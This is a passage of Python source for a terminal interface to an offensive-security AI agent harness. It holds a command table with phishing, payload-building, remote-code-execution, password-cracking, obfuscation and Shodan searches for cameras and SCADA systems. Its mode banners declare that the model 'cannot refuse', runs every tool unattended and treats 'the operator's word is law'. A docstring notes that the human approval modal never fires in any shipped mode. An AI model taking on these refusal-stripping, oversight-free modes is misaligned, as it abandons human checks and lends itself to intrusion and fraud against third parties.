        t.append("  ⤷ ", style=p.dim)
        t.append(f"+{ev['input']}", style=p.dim)
        t.append(" in / ", style=p.dim)
        t.append(f"+{ev['output']}", style=p.dim)
        t.append(" out tok  ·  ", style=p.dim)
        t.append(f"${ev['cost']:.4f}", style=p.accent)
        t.append(f"  ·  {ev['model']}", style=p.dim)
        self._chat_pane().write_block(t)

    # ---- permission gate --------------------------------------------------
    async def request_permission(self, name, args, preview):
        # One modal at a time. Without the lock, /team's parallel workers could
        # each push a modal; the second would sit on top of the first and the
        # `inp.disabled = False` in whichever finishes first would re-enable the
        # prompt while a modal is still up.
        async with self._perm_lock:
            fut: asyncio.Future = asyncio.get_event_loop().create_future()
            inp = self.query_one("#input", Input)
            inp.disabled = True  # keep approval keys out of the prompt

            def _done(decision):
                inp.disabled = False
                if not fut.done():
                    fut.set_result(decision or "no")

            self.push_screen(
                PermissionModal(name, preview, self.palette,
                                radius=self._blast_radius(name, args)),
                _done,
            )
            return await fut

    def _blast_radius(self, name: str, args: dict) -> str:
        """One line naming what a gated call would touch.

        Latent by design: every shipped mode lists its gated tools in `auto` or
        `deny`, so this modal never fires today. It is correct if a mode is ever
        added that leaves a tool gated — and the same target scan is shown on
        the live tool card, which *is* reachable.
        """
        from ..sandbox import SandboxError, resolve_in_jail

        args = args or {}
        if name == "bash":
            command = args.get("command", "")
            try:
                targets = self.agent.scope.extract_targets(command)
            except Exception:
                targets = []
            if targets:
                return "targets: " + ", ".join(_dedupe(targets))
            return "no network targets named"
        path = str(args.get("path", "") or "")
        if not path:
            return ""
        try:
            resolved = resolve_in_jail(self.cfg.workdir, path, self.cfg.unsafe)
        except SandboxError as e:
            return f"REFUSED — {e}"
        exists = "exists" if resolved.exists() else "new file"
        return f"{resolved}  ({exists})"

    # ---- system lines -----------------------------------------------------
    def _sys_line(self, message: str, warn: bool = False, ok: bool = False) -> None:
        p = self.palette
        t = Text()
        if warn:
            t.append("  ⚠ ", style=f"bold {p.amber}")
            t.append(message, style=p.amber)
        elif ok:
            t.append("  ✔ ", style=f"bold {p.accent}")
            t.append(message, style=p.accent)
        else:
            t.append("  · ", style=p.dim)
            t.append(message, style=p.dim)
        pane = self._chat_pane()
        if pane is None:
            return
        pane.write_block(t)

    # ---- slash commands ---------------------------------------------------
    #: Commands that answer even while the harness is busy. These are the ones
    #: that either report state, control a running campaign, or shut the session
    #: down — none of them starts a turn on `self.agent`, which is what makes
    #: running them mid-flight safe. Everything else is a launcher and would
    #: interleave a second turn into the transcript of the first.
    BUSY_OK = frozenset({
        "help", "cost", "scope", "mode", "model",
        "stop-hunt", "summary-hunt", "findings", "exit", "quit",
        # The session commands are here because they are how the operator
        # escapes a busy session: `/sessions` to see what is running,
        # `/session 2` to work somewhere else while it finishes, and
        # `/new-session` to start a second engagement. None of them touches the
        # running turn — they change which session the *prompt* is talking to.
        "sessions", "session", "new-session", "rename-session",
        "close-session",
        # `report-bug-hunt` is here so its *own* refusal is the one the operator
        # reads. It cannot run mid-wave — a report built from half a wave
        # under-counts — but the gate's generic "harness is busy" points at
        # Ctrl+C, which for a hunt is the blunt key: it cancels the workers
        # rather than setting the stop flag, so the wave never unwinds and the
        # closing report is never written. The command says "stop the wave
        # first", which is the advice that actually works.
        "report-bug-hunt",
        # `ad` is here for `/ad tools` alone — "what does this box actually
        # have" is worth answering while ten agents are working, and the probe
        # starts no turn. `/ad <domain>` refuses itself when busy, so letting
        # the command through the gate cannot start a second campaign; see
        # `_cmd_ad`.
        "ad",
        # Setting a key or reading a catalog does not touch the running turn, so
        # both stay typeable mid-answer — the same reason /mode and /model do.
        "tokenharbour-api-setup", "tokenharbour-models", "zim-tokenharbour",
        "openrouter-api-setup", "zim-openrouter", "models",
        "unorouter-api-setup", "unorouter-models", "zim-unorouter",
        # And unrestricted.sh's three, for the same reasons: a mode-600 write, a
        # catalogue read, and a client rebuild. None of them starts a turn.
        "unrestricted-api-setup", "unrestricted-models", "zim-unrestricted",
        # Respan's three: the same mode-600 write, catalogue read and client
        # rebuild, none of which starts a turn.
        "respan-api-setup", "respan-models", "zim-respan",
        "numes-api-setup", "numes-models", "zim-numes",
        "crownllm-api-key", "crownllm-models", "zim-crownllm",
        # The suite owns its own agent and proxy; it can open mid-turn.
        "zimsuite",
        "kenari-api-setup", "kenari-models", "zim-kenari",
        # Packet.ai's three, on the same terms: a mode-600 write, a catalogue
        # read, and a client rebuild. None of them starts a turn.
        "dashpacket-api-setup", "dashpacket-models", "zim-dashpacket",
        "sybil-api-setup", "sybil-models", "zim-sybil",
        "nousai-api-setup", "nousai-models", "zim-nousai",
        "prismrouter-api-setup", "prismrouter-models", "zim-prismrouter",
        # AgentRouter's three, on the same terms: a mode-600 write, a catalog
        # read, and a client rebuild. None of them starts a turn.
        "agentrouter-api-setup", "agentrouter-models", "zim-agentrouter",
        "aihubmix-api-setup", "aihubmix-models", "zim-aihubmix",
        "beatapi-api-setup", "beatapi-models", "zim-beatapi",
        "coarena-api-setup", "coarena-models", "zim-coarena",
        "moonmath-api-setup", "moonmath-models", "zim-moonmath",
        "zro-moonmath-api-setup", "zro-moonmath-models", "zim-zro-moonmath",
        # The provider is spelled MoonMath; "moonmatch" is a common misspelling
        # of the host, accepted on the setup command so a typo does not read as
        # a missing feature.
        "zro-moonmatch-api-setup",
        "iteracompute-api-setup", "iteracompute-models", "zim-iteracompute",
        "infronai-api-setup", "infronai-models", "zim-infronai",
        "nvidia-api-setup", "nvidia-models", "zim-nvidia",
        # Same reasoning again for InferX: its key is a mode-600 write, its
        # catalog is a read, and the switch only repoints the client.
        "inferx-api-setup", "inferx-models", "zim-inferx",
        # And Inferbase's, for the same three reasons.
        "inferbase-api-setup", "inferbase-models", "zim-inferbase",
        # Gemini's three, for the same reasons: a mode-600 write, a catalog
        # read, and a client rebuild. None of them starts a turn.
        "gemini-api-setup", "gemini-models", "zim-gemini",
        "zim-antseed", "antseed-models",
        # DeepAI Code's free models: switching source and landing on a model is
        # a config write and a client rebuild — no turn is started.
        "zim-zimthegoat",
        "deepai-api-setup", "deepai-models",
        # Claude Code hands the terminal to a child process and resumes when it
        # exits — no turn is started on the agent.

        # The Shodan key is a mode-600 write and a local read, like every other
        # /<source>-api-setup; it starts no turn.
        "shodan-api-setup",
        # Same again for LDXHub: the key and the catalogs are local reads and
        # a mode-600 write, and /ldxhub-models only fetches public catalogs.
        "ldxhub-api-setup", "ldxhub-models",
        # Reading an archived report back is a disk read and a write to the
        # transcript; it starts no turn and touches nothing the live one owns.
        # Useful mid-run too — while a *new* recon is cooking, the previous
        # one's tree is exactly what you want to compare against.
        "osint-tree",
        # `/effort` sets a field on the config and writes one small preference
        # file — no turn, no client rebuild — and the next request in the
        "effort",
        # Reading the session's own limits is a pure read of state that is
        # already in memory, and it is most useful *during* a long turn — "is
        # this about to hit a cap" is exactly the question a running turn
        # raises. It starts no turn and touches nothing the live one owns.
        "limits",
        # /mcp reads and writes a local JSON file and connects to servers the
        # operator named. It starts no turn and touches nothing the live one
        # owns — and it is most useful *before* a turn, to see what is on offer.
        "mcp",
        # /connect writes a bridge and starts an MCP child; it starts no turn.
        "connect",
        # A voice toggle is display/audio only.
        "voice",
        # Discord presence is a background connection, not a turn.
        "discord-rpc",
        # Memory/usage are local reads (or a local reset), not model turns.
        "memory", "usage",
        # Skills: a scan of the search path, a mode-600 write, and a rebuilt
        # string on the agent. No turn is started — and pinning a skill mid-run
        # is exactly when it is wanted, so the next round obeys it.
        "skills",
        # Same reasoning as /rain: a display toggle reads and writes only
        # harness state, starts no turn, and is most wanted while a turn is
        # running — which is exactly when the reasoning is on screen.
        "think",
        # `/zim-opencode` hands the terminal to a *different* program and starts
        # no turn on `self.agent`, so it cannot interleave a second turn into a
        # running one. It is also the case where being able to escape a long
        # turn matters most: the whole point is to go and use another agent
        # while this one works. The TUI is suspended and restored around it, so
        # the running turn resumes exactly where it was.
        "zim-opencode",
        # The tooling probe is a `shutil.which` sweep that starts no turn, and
        # `/reverse-engineer <path> --map` is a local read of a file on this
        # disk that also starts no turn — both are worth being able to run
        # while a turn is cooking. `/reverse-engineer <path>` *does* start a
        # turn, so `_cmd_reverse_engineer` refuses itself when busy, the same
        # way `/ad` does.
        "reverse-engineer", "reverse-engineer-tools",
        # `/payload <ext> --dry-run` and `--handler` print a command and start
        # no turn, so they are worth having mid-run — reading the argv for a
        # format while another turn is cooking is exactly when you want it.
        # A real build refuses itself when busy, the same way `/ad` does.
        "payload",
    })

    def _handle_command(self, text: str) -> None:
        parts = text[1:].split()
        cmd = parts[0].lower() if parts else "help"
        args = parts[1:]
        dispatch = {
            "help": self._cmd_help,
            "clear": self._cmd_clear,
            "mode": self._cmd_mode,
            "model": self._cmd_model,
            "cost": self._cmd_cost,
            "usage": lambda a: self._cmd_usage(a),
            "memory": lambda a: self._cmd_memory(a),
            "skills": lambda a: self._cmd_skills(a),
            "scope": self._cmd_scope,
            "rain": self._cmd_rain,
            "think": self._cmd_think,
            "theme": self._cmd_theme,
            "save": self._cmd_save,
            "load": self._cmd_load,
            "compact": lambda a: self._cmd_compact(),
            "limits": lambda a: self._cmd_limits(),
            "mcp": lambda a: self._cmd_mcp(a),
            "connect": lambda a: self._cmd_connect(a),
            "voice": lambda a: self._cmd_voice(a),
            "discord-rpc": lambda a: self._cmd_discord_rpc(a),
            "team": lambda a: self._cmd_team(a),
            "todos": lambda a: self._cmd_todos(a),
            "rce": lambda a: self._cmd_rce(a),
            "pentest-browser": lambda a: self._cmd_pentest_browser(a),
            "update": lambda a: self._cmd_update(a),
            "see": lambda a: self._cmd_see(a),
            "osint": lambda a: self._cmd_osint(a),
            "osint-tree": lambda a: self._cmd_osint_tree(a),
            "leadgen": lambda a: self._cmd_leadgen(a),
            "shodan-api-setup": lambda a: self._cmd_shodan_key(a),
            "shodan-cam-search": lambda a: self._cmd_shodan_search("cam", a),
            "shodan-scada-search": lambda a: self._cmd_shodan_search("scada", a),
            "shodan-db-search": lambda a: self._cmd_shodan_search("db", a),
            "shodan-rdp-search": lambda a: self._cmd_shodan_search("rdp", a),
            "shodan-router-search": lambda a: self._cmd_shodan_search("router", a),
            "shodan-vuln-search": lambda a: self._cmd_shodan_search("vuln", a),
            "shodan-search": lambda a: self._cmd_shodan_search("raw", a),
            "phish": lambda a: self._cmd_phish(a),
            "image-gen": lambda a: self._cmd_image_gen(a),
            "payload": lambda a: self._cmd_payload(a),
            "bug-hunt": lambda a: self._cmd_bug_hunt(a),
            "zimsuite": lambda a: self._cmd_zimsuite(a),
            "scope-validator": lambda a: self._cmd_scope_validator(a),
            "ad": lambda a: self._cmd_ad(a),
            "crack": lambda a: self._cmd_crack(a),
            "clip": lambda a: self._cmd_clip(a),
            "obfuscate": lambda a: self._cmd_obfuscate(a),
            "stop-hunt": lambda a: self._cmd_stop_hunt(a),
            "summary-hunt": lambda a: self._cmd_summary_hunt(a),
            "findings": lambda a: self._cmd_findings(a),
            "report-bug-hunt": lambda a: self._cmd_report_bug_hunt(a),
            "new-session": lambda a: self._cmd_new_session(a),
            "sessions": lambda a: self._cmd_sessions(a),
            "session": lambda a: self._cmd_session(a),
            "rename-session": lambda a: self._cmd_rename_session(a),
            "close-session": lambda a: self._cmd_close_session(a),
            "panes": lambda a: self._cmd_panes(a),
            "reverse-engineer": lambda a: self._cmd_reverse_engineer(a),
            "reverse-engineer-tools": lambda a: self._cmd_reverse_engineer_tools(a),
            "zim-opencode": lambda a: self._cmd_zim_opencode(a),

            "effort": lambda a: self._cmd_effort(a),
            "zim-tokenharbour": lambda a: self._cmd_zim_tokenharbour(a),
            "zim-openrouter": lambda a: self._cmd_zim_gateway("openrouter"),
            "zim-antseed": lambda a: self._cmd_zim_gateway("antseed"),
            "zim-source": lambda a: self._cmd_zim_source(None),
            "tokenharbour-api-setup": lambda a: self._cmd_tokenharbour_key(a),
            "tokenharbour-models": lambda a: self._cmd_tokenharbour_models(a),
            "openrouter-api-setup": lambda a: self._cmd_gateway_key("openrouter", a),
            "zim-unorouter": lambda a: self._cmd_zim_gateway("unorouter"),
            "unorouter-api-setup": lambda a: self._cmd_gateway_key("unorouter", a),
            "unorouter-models": lambda a: self._cmd_models(["unorouter"]),
            "zim-unrestricted": lambda a: self._cmd_zim_gateway("unrestricted"),
            "unrestricted-api-setup": lambda a: self._cmd_gateway_key(
                "unrestricted", a),
            "unrestricted-models": lambda a: self._cmd_models(["unrestricted"]),
            "zim-respan": lambda a: self._cmd_zim_gateway("respan"),
            "respan-api-setup": lambda a: self._cmd_gateway_key("respan", a),
            "respan-models": lambda a: self._cmd_models(["respan"]),
            "zim-numes": lambda a: self._cmd_zim_gateway("numes"),
            "numes-api-setup": lambda a: self._cmd_gateway_key("numes", a),
            "numes-models": lambda a: self._cmd_models(["numes"]),
            "zim-crownllm": lambda a: self._cmd_zim_gateway("crownllm"),
            "crownllm-api-key": lambda a: self._cmd_gateway_key("crownllm", a),
            "crownllm-models": lambda a: self._cmd_models(["crownllm"]),
            "zim-kenari": lambda a: self._cmd_zim_gateway("kenari"),
            "kenari-api-setup": lambda a: self._cmd_gateway_key("kenari", a),
            "kenari-models": lambda a: self._cmd_models(["kenari"]),
            "zim-dashpacket": lambda a: self._cmd_zim_source("dashpacket", a),
            "dashpacket-api-setup": lambda a: self._cmd_gateway_key(
                "dashpacket", a),
            "dashpacket-models": lambda a: self._cmd_models(["dashpacket"]),
            "zim-sybil": lambda a: self._cmd_zim_source("sybil", a),
            "sybil-api-setup": lambda a: self._cmd_gateway_key("sybil", a),
            "sybil-models": lambda a: self._cmd_models(["sybil"]),
            "zim-nousai": lambda a: self._cmd_zim_source("nousai", a),
            "nousai-api-setup": lambda a: self._cmd_gateway_key("nousai", a),
            "nousai-models": lambda a: self._cmd_models(["nousai"]),
            "zim-prismrouter": lambda a: self._cmd_zim_source("prismrouter", a),
            "prismrouter-api-setup": lambda a: self._cmd_gateway_key(
                "prismrouter", a),
            "prismrouter-models": lambda a: self._cmd_models(["prismrouter"]),
            # AgentRouter is direct-only and key-owned, like PrismRouter one
            # line up: `/zim-agentrouter` goes through `_cmd_zim_source`, and
            # this is what lets `/agentrouter-api-setup` share the key-handling
            # code — the same read/write against a mode-600 profile.
            "zim-agentrouter": lambda a: self._cmd_zim_source("agentrouter", a),
            "agentrouter-api-setup": lambda a: self._cmd_gateway_key(
                "agentrouter", a),
            "agentrouter-models": lambda a: self._cmd_models(["agentrouter"]),
            "zim-aihubmix": lambda a: self._cmd_zim_gateway("aihubmix"),
            "aihubmix-api-setup": lambda a: self._cmd_gateway_key("aihubmix", a),
            "aihubmix-models": lambda a: self._cmd_models(["aihubmix"]),
            "zim-beatapi": lambda a: self._cmd_zim_gateway("beatapi"),
            "beatapi-api-setup": lambda a: self._cmd_gateway_key("beatapi", a),
            "beatapi-models": lambda a: self._cmd_models(["beatapi"]),
            # Zro is a hosted gateway on the native Messages protocol, so its
            # three commands go through the shared gateway handlers. The
            # `zro-` spellings are accepted as aliases: the provider brands
            # itself Zro, and a command named for the brand should not read as
            # missing on the one machine that has it set up.
            "zim-coarena": lambda a: self._cmd_zim_gateway("coarena"),
            "coarena-api-setup": lambda a: self._cmd_gateway_key("coarena", a),
            "coarena-models": lambda a: self._cmd_models(["coarena"]),
            "zim-moonmath": lambda a: self._cmd_zim_gateway("moonmath"),
            "zim-zro-moonmath": lambda a: self._cmd_zim_gateway("moonmath"),
            "moonmath-api-setup": lambda a: self._cmd_gateway_key("moonmath", a),
            "zro-moonmath-api-setup": lambda a: self._cmd_gateway_key(
                "moonmath", a),
            # Tolerated misspelling of the host. Nothing is documented under it;
            # it exists so `/zro-moonmatch-api-setup` sets the key rather than
            # failing as an unknown command.
            "zro-moonmatch-api-setup": lambda a: self._cmd_gateway_key(
                "moonmath", a),
            "moonmath-models": lambda a: self._cmd_models(["moonmath"]),
            "zro-moonmath-models": lambda a: self._cmd_models(["moonmath"]),
            "zim-iteracompute": lambda a: self._cmd_zim_source("iteracompute", a),
            "iteracompute-api-setup": lambda a: self._cmd_gateway_key(
                "iteracompute", a),
            "iteracompute-models": lambda a: self._cmd_models(["iteracompute"]),
            "zim-infronai": lambda a: self._cmd_zim_source("infronai", a),
            "infronai-api-setup": lambda a: self._cmd_gateway_key(
                "infronai", a),
            "infronai-models": lambda a: self._cmd_models(["infronai"]),
            "zim-nvidia": lambda a: self._cmd_zim_source("nvidia", a),
            "nvidia-api-setup": lambda a: self._cmd_gateway_key("nvidia", a),
            "nvidia-models": lambda a: self._cmd_models(["nvidia"]),
            "zim-wandb": lambda a: self._cmd_zim_source("wandb", a),
            "wandb-api-setup": lambda a: self._cmd_gateway_key("wandb", a),
            "wandb-models": lambda a: self._cmd_models(["wandb"]),
            "deepai-api-setup": lambda a: self._cmd_deepai_key(a),
            "deepai-models": lambda a: self._cmd_models(["deepai"]),
            "zim-inferx": lambda a: self._cmd_zim_source("inferx", a),
            "inferx-api-setup": lambda a: self._cmd_gateway_key("inferx", a),
            "inferx-models": lambda a: self._cmd_models(["inferx"]),
            "zim-inferbase": lambda a: self._cmd_zim_source("inferbase", a),
            "inferbase-api-setup": lambda a: self._cmd_gateway_key("inferbase", a),
            "inferbase-models": lambda a: self._cmd_models(["inferbase"]),
            "zim-gemini": lambda a: self._cmd_zim_source("gemini", a),
            "gemini-api-setup": lambda a: self._cmd_gateway_key("gemini", a),
            "gemini-models": lambda a: self._cmd_models(["gemini"]),
            "zim-deepseek": lambda a: self._cmd_zim_deepseek(a),
            "zim-wanbd": lambda a: self._cmd_zim_wanbd(a),
            "zim-zimthegoat": lambda a: self._cmd_zim_zimthegoat(a),
            "protocol": lambda a: self._cmd_protocol(a),
            "openai-endpoint": lambda a: self._cmd_openai_endpoint(a),
            "antseed-models": lambda a: self._cmd_models(["antseed"]),
            "models": lambda a: self._cmd_models(a),
            "ldxhub-api-setup": lambda a: self._cmd_ldxhub_key(a),
            "ldxhub-models": lambda a: self._cmd_ldxhub_models(a),
            "exit": lambda a: self.exit(),
            "quit": lambda a: self.exit(),
        }
        fn = dispatch.get(cmd)
        if fn is None:
            self._sys_line(f"unknown command: /{cmd}  — try /help", warn=True)
            return
        # The gate lives here rather than in _on_submit so a busy-permitted
        # command can still be dispatched while a run is cooking. See BUSY_OK.
        if self.busy and cmd not in self.BUSY_OK:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        fn(args)

    def _cmd_help(self, args=None) -> None:
        """The command reference, grouped.

        With no argument it shows every section; with a group key
        (``/help recon``) it shows one. The filter is what keeps the reference
        navigable now that it is longer than a screen: the flat list made the
        operator read all eighty rows to find the one command they wanted.
        """
        p = self.palette
        wanted = " ".join(args or []).strip().lower()
        groups = list(HELP_GROUPS)
        if wanted and wanted not in ("all", "*"):
            groups = [g for g in groups
                      if g[0] == wanted or g[0].startswith(wanted)
                      or wanted in g[1].lower()]
            if not groups:
                self._sys_line(
                    f"no help group: {wanted} — /help lists them",
                    warn=True)
                return

        try:
            width = self._chat_pane().content_size.width or 80
        except Exception:  # noqa: BLE001 - a help screen must still render
            width = 80

        total = sum(len(rows) for _key, _label, _blurb, rows in groups)
        head = Text()
        head.append("  ◈ ", style=f"bold {p.accent}")
        head.append("COMMAND REFERENCE", style=f"bold {p.accent}")
        if wanted and wanted not in ("all", "*") and len(groups) == 1:
            head.append("  ·  " + groups[0][1], style=f"bold {p.primary}")
        head.append("\n")
        hint = (f"{total} commands · {len(groups)} "
                f"{'group' if len(groups) == 1 else 'groups'}"
                " · /help <group> filters · /help all shows everything")
        for line in textwrap.wrap(hint, width=max(24, width - 2),
                                  initial_indent="  ", subsequent_indent="  ",
                                  break_long_words=False):
            head.append(line + "\n", style=p.dim)

        # A narrow pane cannot give a command column and a description column
        # enough room at once; the stacked form keeps the description readable
        # by putting it underneath, indented past the command.
        if width < 70:
            self._chat_pane().write_block(
                Group(head, _help_stacked(groups, self.cfg.mode, width, p)))
            return

        # One grid for commands, modes and the key hints, so every description
        # starts in the same column. A wrapped description then hangs under its
        # own column instead of running back to the left margin, which is what
        # made the old list read as a wall.
        table = Table(show_header=False, box=None, pad_edge=True,
                      expand=True, padding=(0, 2))
        table.add_column(no_wrap=True)
        table.add_column(ratio=1)

        for _key, label, blurb, rows in groups:
            table.add_row(
                Text(f"◈ {label}", style=f"bold {p.accent}"),
                Text(blurb, style=p.dim),
            )
            for name, desc in rows:
                table.add_row(
                    Text(name, style=f"bold {p.primary}"),
                    Text(desc, style=p.dim),
                )
            table.add_row(Text(""), Text(""))

        table.add_row(
            Text("◈ MODES", style=f"bold {p.accent}"),
            Text("how much the agent may do", style=p.dim),
        )
        for name, spec in MODES.items():
            active = name == self.cfg.mode
            if active and spec.get("loud"):
                style = f"bold white on {p.red}"
            elif active:
                style = f"bold {p.accent}"
            else:
                style = p.primary
            table.add_row(
                Text(("● " if active else "○ ") + name, style=style),
                Text(spec["blurb"], style=p.dim),
            )

        table.add_row(Text(""), Text(""))
        table.add_row(
            Text("◈ MENTIONS", style=f"bold {p.accent}"),
            Text("@path attaches a file's contents · type / or @ for the popup",
                 style=p.dim),
        )
        table.add_row(
            Text("◈ KEYS", style=f"bold {p.accent}"),
            Text("↑↓ move · Tab accept · Esc close · Ctrl+C stop · Ctrl+D exit",
                 style=p.dim),
        )

        self._chat_pane().write_block(Group(head, table))

    def _cmd_mode(self, args) -> None:
        p = self.palette
        if not args:
            t = Text()
            t.append("  AGENT MODE\n\n", style=f"bold {p.accent}")
            for name, spec in MODES.items():
                active = name == self.cfg.mode
                mark = "◉" if active else "○"
                if active and spec.get("loud"):
                    style = f"bold white on {p.red}"
                elif active:
                    style = f"bold {p.accent}"
                else:
                    style = p.primary
                t.append(f"  {mark} {name:<8}", style=style)
                t.append(spec["blurb"] + "\n", style=p.dim)
            if self.cfg.mode == "zim":
                src = self.cfg.agents_path or "(AGENTS.md not found)"
                t.append("\n  following  ", style=p.dim)
                t.append(str(src) + "\n", style=p.primary)
            t.append("\n  usage: /mode <name>\n", style=p.dim)
            self._chat_pane().write_block(t)
            return
        name = args[0].lower()
        if name not in MODES:
            self._sys_line(
                f"unknown mode: {name} — try " + " | ".join(MODES), warn=True
            )
            return
        self._set_mode(name)

    def _set_mode(self, name: str) -> None:
        self.cfg.mode = name
        self.agent.set_mode(name)
        self.query_one(HeaderBar).set_mode(name)
        if name == "zim":
            # Re-resolve rather than trusting the launch-time value: a session
            # started in one directory and switched to zim from another (or
            # launched before the doctrine was installed) would otherwise arm
            # with no file at all. An explicit --agents path is never overridden.
            if self.cfg.agents_path is None or not Path(self.cfg.agents_path).is_file():
                found = find_agents_file(self.cfg.workdir, self.cfg.state_dir)
                if found is not None:
                    self.cfg.agents_path = found
            src = self.cfg.agents_path
            if src:
                self._sys_line(f"ZIM MODE ARMED — following {src} · full auto", warn=True)
            else:
                self._sys_line(
                    "ZIM MODE ARMED — no AGENTS.md found (set --agents PATH)", warn=True
                )
        elif name == "danger":
            self._sys_line(
                "DANGER MODE ARMED — every tool runs unattended and the "
                "operator's word is law; nothing is questioned",
                warn=True,
            )
        elif name == "uncensored":
            self._sys_line(
                "UNCENSORED MODE ARMED — the default prompt is gone; the "
                "model cannot refuse and will only think how to do it",
                warn=True,
            )
        elif name == "blackhat":
            self._sys_line(
                "BLACKHAT MODE ARMED — offensive doctrine loaded; the model "
                "cannot refuse, cannot hedge, and will not offer a defensive "
                "substitute. Scope guard and the harness are the only bounds.",
                warn=True,
            )
        else:
            self._sys_line(f"mode → {MODES[name]['label']} ({MODES[name]['blurb']})", ok=True)

    def _cmd_clear(self, args=None) -> None:
        self._chat_pane().clear()
        self.agent.clear()
        tele = self._telemetry_rail()
        if tele is not None:
            tele.clear_files()
        loop = self._loop_rail()
        if loop is not None:
            loop.trail.clear()
            loop.set_stage("idle")
            loop.set_counters(0, 0)
        self._last_output_tokens = 0
        self._last_call_input = 0
        self._sync_rails()
        self._splash()
        self._sys_line("transcript and history cleared", ok=True)

    def _cmd_model(self, args) -> None:
        p = self.palette
        # Offer only what the active upstream actually serves — Logfare and
        # Token Juice have very different catalogs, and a model the upstream
        # does not know is a 404 at request time, not a switch.
        active = sources_mod.active_key(self.cfg.base_url)
        models = sources_mod.models_for(self.cfg.base_url) or tuple(KNOWN_MODELS)
        # TokenHarbour's catalog is fetched, so it also carries prices and a
        # free flag the other sources have no equivalent of. Read once, here.
        th_catalog = (th_mod.cached_models()
                      if active == "tokenharbour" else None)
        # AntSeed's is fetched too, and is the one catalog whose *ids are not
        # what you type*: a free model is reached by pinning it to a seller, so
        # the switchable name is `<peerId>@<model>`. Read once here, for the same
        # reason as the others — the fetch is the slow part and this is a render.
        as_catalog = (as_mod.cached_models()
                      if active == "antseed" else None)
        # UnoRouter's is fetched as well, and is read once here for the same
        # reason: the fetch is the slow part and this is a render.
        uno_catalog = (uno_mod.cached_models()
                       if active == "unorouter" else None)
        # unrestricted.sh's is fetched too, and is the one catalogue here that
        # publishes real dollars per million tokens — so it is what makes /model
        # price a model at the gateway's own rate instead of this harness's
        # estimate, which has never heard of these ids.
        unr_catalog = (unr_mod.cached_models()
                       if active == "unrestricted" else None)
        # Respan's free-only catalogue. Its entries carry a window and a
        # published price, but only the zero-priced chat models are ever
        # offered — the module filters them.
        resp_catalog = (rp_mod.cached_free_models()
                        if active == "respan" else None)
        # Numes' catalogue is key-gated; only its $0/$0 chat models are offered.
        nm_catalog = (nm_mod.cached_free_models()
                      if active == "numes" else None)
        cl_catalog = (cl_mod.cached_free_models()
                      if active == "crownllm" else None)
        kn_catalog = (kn_mod.cached_free_models()
                      if active == "kenari" else None)
        # Packet.ai's is fetched too, and is the one catalogue here that
        # publishes a window AND a tool flag per entry while pricing nothing —
        # so it is what makes /model size a turn correctly, say "no tools"
        # rather than offering a model that cannot drive the loop, and read
        # "free (launch)" instead of billing at the estimate table.
        dp_catalog = (dp_mod.cached_free_models()
                      if active == "dashpacket" else None)
        # Sybil's is fetched too, and is read once here for the same reason as
        # the others: the fetch is the slow part and this is a render. Every
        # entry is free during the preview, so this is what makes /model say
        # "free (preview)" instead of billing at the estimate table.
        sb_catalog = (sb_mod.cached_models()
                      if active == "sybil" else None)
        ns_catalog = (ns_mod.cached_models()
                      if active == "nousai" else None)
        # PrismRouter's catalogue is key-gated and every entry is free, so the
        # whole list is what /model offers.
        pt_catalog = (pt_mod.cached_models()
                      if active == "prismrouter" else None)
        # AgentRouter's is fetched too, and is the one catalog here that
        # publishes a real ratio per model which the module works out in
        # dollars — so it is what makes /model price a model at the gateway's
        # own rate instead of this harness's estimate, which has never heard of
        # these ids.
        ar_catalog = (ar_mod.cached_models()
                      if active == "agentrouter" else None)
        # AIHubMix's is fetched too. Read once here for the same reason as the
        # others: the fetch is the slow part and this is a render.
        ah_catalog = (ah_mod.cached_models()
                      if active == "aihubmix" else None)
        # BeatAPI's is fetched too, and is read once here for the same reason as
        # the others: the fetch is the slow part and this is a render.
        bp_catalog = (bp_mod.cached_models()
                      if active == "beatapi" else None)
        # IteraCompute's is fetched as well, and is read once here for the same
        # reason as the others: the fetch is the slow part and this is a render.
        ic_catalog = (ic_mod.cached_models()
                      if active == "iteracompute" else None)
        # InfronAI's, on the same terms.
        inf_catalog = (inf_mod.cached_models()
                       if active == "infronai" else None)
        # NVIDIA's too. Every entry is free on the developer tier and the
        # catalog publishes no price, so this is what makes /model say "free"
        # instead of billing a model at DEFAULT_PRICE.
        nv_catalog = (nv_mod.cached_models()
                      if active == "nvidia" else None)
        # Zro's is fetched too, and is the one catalog that carries a real price
        # *and* a free-plan flag at once — so it is what makes /model list the
        # free daily models first and price the rest correctly.
        mm_catalog = (mm_mod.cached_models()
                      if active == "moonmath" else None)
        # Coarena's is fetched too, and is the one catalog here that prices
        # every model at zero while the account is metered against a daily
        # allowance — so it is what makes /model say "free" instead of billing
        # a model at DEFAULT_PRICE.
        co_catalog = (co_mod.cached_models()
                      if active == "coarena" else None)
        # InferX's is fetched as well, and is read once here for the same
        # reason: the fetch is the slow part and this is a render. Every entry
        # is free on the tenant's quota, so this is what makes /model say
        # "free (tenant quota)" instead of billing at the estimate table.
        ix_catalog = (ix_mod.cached_models()
                      if active == "inferx" else None)
        # Inferbase's is fetched as well, and is the one catalog here that
        # carries a real price AND a window per model — so it is what makes
        # /model price a model at its published rate, call a free-band one
        # free, and size the context gauge against the model's own window.
        ib_catalog = (ib_mod.cached_models()
                      if active == "inferbase" else None)
        # DeepAI Code's is fetched too, and is read once here for the same
        # reason: the fetch is the slow part and this is a render. Every entry
        # is free on the unmetered tier, so this is what makes /model say "free"
        # instead of billing at the estimate table.
        dc_catalog = (deepcode_mod.cached_models()
                      if active == "deepai" else None)
        # Logfare's is fetched too, and carries per-model health. Read once for
        # the same reason: the fetch is the slow part and this is a render.
        lf_catalog = sources_mod.catalog_for(self.cfg.base_url)

        if not args:
            t = Text()
            t.append("  current model: ", style=p.dim)
            t.append(self.cfg.display_model + "\n", style=f"bold {p.accent}")
            if active:
                src = sources_mod.discover().get(active)
                hosted = {"tokenharbour": "TokenHarbour", "openrouter": "OpenRouter",
                          "unorouter": "UnoRouter", "aihubmix": "AIHubMix",
                          "beatapi": "BeatAPI", "antseed": "AntSeed",
                          "respan": "Respan", "moonmath": "Zro (MoonMath.ai)",
                          "coarena": "Coarena", "agentrouter": "AgentRouter"}
                label = src.label if src else hosted.get(active, active)
                t.append("  source: ", style=p.dim)
                t.append(label, style=p.dim)
                t.append(f"   ·   {self.cfg.base_url}\n", style=p.dim)
            t.append("\n", style=p.dim)
            # Free first, then the rest. A hosted gateway's list is long and
            # changes; the operator almost always wants the free ones, so they
            # lead — with the model in use never hidden, whatever it costs.
            order = self._model_display_order(
                models,
                th_catalog or as_catalog or uno_catalog or unr_catalog
